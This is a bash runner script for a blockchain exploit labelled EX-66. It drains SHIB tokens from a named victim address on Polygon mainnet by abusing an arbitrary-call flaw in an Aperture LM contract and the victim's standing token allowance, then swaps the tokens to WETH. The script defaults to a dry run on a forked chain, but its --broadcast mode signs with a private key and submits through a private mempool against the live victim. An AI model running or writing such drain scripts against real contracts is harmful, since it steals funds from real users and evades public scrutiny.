#!/usr/bin/env bash
# EX-66 Aperture LM Polygon V3/V4 arbitrary-call SHIB drain (Polygon PoS, chain id 137).
# DEFAULTS TO DRY-RUN. Broadcasting additionally requires --broadcast, CONFIRM_BROADCAST=YES,
# PRIVATE_KEY, and a private submission endpoint in PRIVATE_RPC_URL (Polygon Private Mempool
# endpoint from the Polygon dashboard, or bloXroute Polygon private submission).
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
RPC_URL="${RPC_URL:?export RPC_URL=<Polygon mainnet JSON-RPC>}"
FORK_RPC_URL="${FORK_RPC_URL:-$RPC_URL}"
PIN_BLOCK="${PIN_BLOCK:-99464028}"
SENDER_ADDRESS="${SENDER_ADDRESS:-0x000000000000000000000000000000000000BEEF}"
MIN_WETH_OUT_WEI="${MIN_WETH_OUT_WEI:-1500000000000000}"

D83D=0xD83d960deBEC397fB149b51F8F37DD3B5CFA8913
VICTIM=0x8470138B6B0C8125853564ece64be21b738819FB
SHIB=0x6f8a06447Ff6FcF75d803135a7de15CE88C1d4ec
WETH=0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619
QUICK_ROUTER=0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff
EXPECTED_D83_CODEHASH=0x44ab4b1d326b10ecc84b992cc0bea7b645febb042de9d59ce24d48bb9bfc7856

abort() { echo "ABORT: $*" >&2; exit 1; }
is_pos() { python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])>0 else 1)' "$1"; }

echo "== EX-66 preflight =="
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[ "$CHAIN_ID" = "137" ] || abort "chain-id=$CHAIN_ID expected 137"
CODEHASH="$(cast code "$D83D" --rpc-url "$RPC_URL" | cast keccak)"
[ "${CODEHASH,,}" = "${EXPECTED_D83_CODEHASH,,}" ] || abort "Aperture V3/V4 code hash mismatch: $CODEHASH"
VBAL="$(cast call "$SHIB" "balanceOf(address)(uint256)" "$VICTIM" --rpc-url "$RPC_URL" | awk '{print $1}')"
VALLOW="$(cast call "$SHIB" "allowance(address,address)(uint256)" "$VICTIM" "$D83D" --rpc-url "$RPC_URL" | awk '{print $1}')"
RESERVES="$(cast call 0x5d7ef765943857649F80907B857358d29aBa3bEB "getReserves()(uint112,uint112,uint32)" --rpc-url "$RPC_URL" | tr '\n' ' ')"
echo "chain_id=$CHAIN_ID D83d=$D83D victim=$VICTIM shib=$SHIB code_hash=$CODEHASH"
echo "victim_shib_wei=$VBAL victim_allowance_wei=$VALLOW"
echo "shib_weth_pair_reserves=[$RESERVES]"
echo "min_weth_out_wei=$MIN_WETH_OUT_WEI"
is_pos "$VBAL" || abort "victim SHIB balance is zero (drained or moved)"
is_pos "$VALLOW" || abort "victim SHIB allowance to D83d is zero (revoked)"
echo "expected: 0.0015197042110072 WETH gross ~\$2.25 at live ETH/USD; net after gas ~\$2.24 (below \$5 threshold; see REPORT.md NO-GO)"

case "$MODE" in
  --dry-run)
    echo "== DRY-RUN (no signing, no broadcast) =="
    SIMULATE_ONLY=1 SENDER_ADDRESS="$SENDER_ADDRESS" MIN_WETH_OUT_WEI="$MIN_WETH_OUT_WEI" \
      forge script script/Exploit.s.sol:ExploitScript \
      --fork-url "$FORK_RPC_URL" --fork-block-number "$PIN_BLOCK" -vv
    echo "DRY-RUN complete: no transaction signed or broadcast."
    ;;
  --broadcast)
    [ "${CONFIRM_BROADCAST:-}" = "YES" ] || abort "set CONFIRM_BROADCAST=YES to broadcast"
    : "${PRIVATE_KEY:?export PRIVATE_KEY=<your funded Polygon EOA private key>}"
    : "${PRIVATE_RPC_URL:?export PRIVATE_RPC_URL=<Polygon Private Mempool endpoint or private tx RPC>; do not default to public mempool}"
    BCAST_RPC="$PRIVATE_RPC_URL"
    BCAST_CHAIN="$(cast chain-id --rpc-url "$BCAST_RPC")"
    [ "$BCAST_CHAIN" = "137" ] || abort "broadcast chain-id=$BCAST_CHAIN expected 137"
    SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
    SENDER_POL="$(cast balance "$SENDER" --rpc-url "$RPC_URL")"
    is_pos "$SENDER_POL" || abort "sender $SENDER has zero POL for gas"
    LIVE_VBAL="$(cast call "$SHIB" "balanceOf(address)(uint256)" "$VICTIM" --rpc-url "$BCAST_RPC" | awk '{print $1}')"
    LIVE_VALLOW="$(cast call "$SHIB" "allowance(address,address)(uint256)" "$VICTIM" "$D83D" --rpc-url "$BCAST_RPC" | awk '{print $1}')"
    is_pos "$LIVE_VBAL" && is_pos "$LIVE_VALLOW" || abort "victim SHIB balance/allowance gone on broadcast RPC"
    LIVE_CODEHASH="$(cast code "$D83D" --rpc-url "$BCAST_RPC" | cast keccak)"
    [ "${LIVE_CODEHASH,,}" = "${EXPECTED_D83_CODEHASH,,}" ] || abort "broadcast code hash mismatch: $LIVE_CODEHASH"
    echo "broadcast preflight OK: sender=$SENDER pol_wei=$SENDER_POL victim_shib_wei=$LIVE_VBAL allowance_wei=$LIVE_VALLOW"
    SIMULATE_ONLY=0 PRIVATE_KEY="$PRIVATE_KEY" MIN_WETH_OUT_WEI="$MIN_WETH_OUT_WEI" \
      forge script script/Exploit.s.sol:ExploitScript \
      --rpc-url "$BCAST_RPC" --broadcast --private-key "$PRIVATE_KEY" -vv
    ;;
  *)
    abort "usage: ./run.sh [--dry-run|--broadcast]"
    ;;
esac
